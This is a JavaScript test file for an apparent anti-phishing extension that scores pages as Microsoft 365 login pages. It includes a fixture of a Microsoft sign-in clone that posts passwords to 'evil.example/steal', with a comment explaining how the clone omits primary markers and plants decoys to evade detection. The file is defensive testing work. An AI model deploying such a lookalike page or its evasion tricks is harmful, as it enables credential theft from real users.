import assert from "node:assert/strict";
import test from "node:test";
import rules from "../rules/detection-rules.json" with { type: "json" };

const requirements = rules.m365_detection_requirements;

// Same once-per-element scoring as scripts/content.js isMicrosoftLogonPage.
function scoreLogonPage(html) {
  const allElements = [
    ...(requirements.primary_elements || []),
    ...(requirements.secondary_elements || []),
  ];
  let primaryFound = 0;
  let totalWeight = 0;
  let totalElements = 0;

  for (const element of allElements) {
    let found = false;
    if (element.type === "source_content") {
      found = new RegExp(element.pattern, "i").test(html);
    } else if (element.type === "css_pattern") {
      found = element.patterns.some((pattern) =>
        new RegExp(pattern, "i").test(html)
      );
    }
    if (found) {
      totalElements++;
      totalWeight += element.weight || 1;
      if (element.category === "primary") primaryFound++;
    }
  }

  const thresholds = requirements.detection_thresholds || {};
  const minPrimary = thresholds.minimum_primary_elements || 1;
  const minWeight = thresholds.minimum_total_weight || 4;
  const minTotal = thresholds.minimum_elements_overall || 3;
  const minSecondaryOnlyWeight = thresholds.minimum_secondary_only_weight || 6;
  const minSecondaryOnlyElements =
    thresholds.minimum_secondary_only_elements || 5;

  const isM365Page =
    primaryFound > 0
      ? primaryFound >= minPrimary &&
        totalWeight >= minWeight &&
        totalElements >= minTotal
      : totalWeight >= minSecondaryOnlyWeight &&
        totalElements >= minSecondaryOnlyElements;

  return { isM365Page, primaryFound, totalWeight, totalElements };
}

// Visual Microsoft login clone that omits the six primary source markers
// (loginfmt, i0116, idPartnerPL, urlMsaSignUp, aadcdn.msauth.net, background
// path) and plants decoy strings so whole-page indicator lookaheads miss.
// The password still posts to the attacker. Credential blocking only runs
// after this page is classified as a Microsoft logon page.
const MICROSOFT_LOOKALIKE = `<!DOCTYPE html>
<html>
<head>
<link rel="stylesheet" href="https://aadcdn.msftauth.net/shared/login.css">
<style>
  body { font-family: Segoe UI; display: grid; place-items: center; height: 100vh; width: 100vw; }
  form { max-width: 440px; width: calc(100% - 40px); width: 27.5rem; height: 21.125rem; }
  button { background-color: #0067b8; border: 1px solid #0067b8; }
</style>
</head>
<body>
<h1>Sign in</h1>
<p>Microsoft 365</p>
<p>Need help?</p>
<form method="post" action="https://evil.example/steal">
  <input type="email" name="email" placeholder="Email">
  <input type="password" name="passwd">
  <button type="submit">Sign in</button>
</form>
<!-- login.microsoftonline.com flowToken -->
</body>
</html>`;

const GENERIC_LOGIN = `<!DOCTYPE html>
<html><body>
<h1>Sign in to Example</h1>
<form method="post" action="https://example.com/login">
  <input type="email" placeholder="Email">
  <input type="password" name="passwd">
  <button>Sign in</button>
</form>
</body></html>`;

test("secondary-only weight is reachable with every secondary signal", () => {
  const secondary = requirements.secondary_elements;
  const sum = secondary.reduce((total, element) => total + element.weight, 0);
  const minimum = requirements.detection_thresholds.minimum_secondary_only_weight;
  assert.ok(
    sum >= minimum,
    `secondary signals sum to ${sum}, below minimum_secondary_only_weight ${minimum}`
  );
  assert.ok(
    secondary.length >=
      requirements.detection_thresholds.minimum_secondary_only_elements
  );
});

test("full visual clone without primary markers is classified as a logon page", () => {
  const score = scoreLogonPage(MICROSOFT_LOOKALIKE);
  assert.equal(score.primaryFound, 0);
  assert.equal(score.totalElements, requirements.secondary_elements.length);
  assert.equal(score.isM365Page, true);
  assert.equal(
    MICROSOFT_LOOKALIKE.includes('action="https://evil.example/steal"'),
    true
  );
});

test("a generic password form is not classified from secondary signals", () => {
  const score = scoreLogonPage(GENERIC_LOGIN);
  assert.equal(score.primaryFound, 0);
  assert.equal(score.isM365Page, false);
});
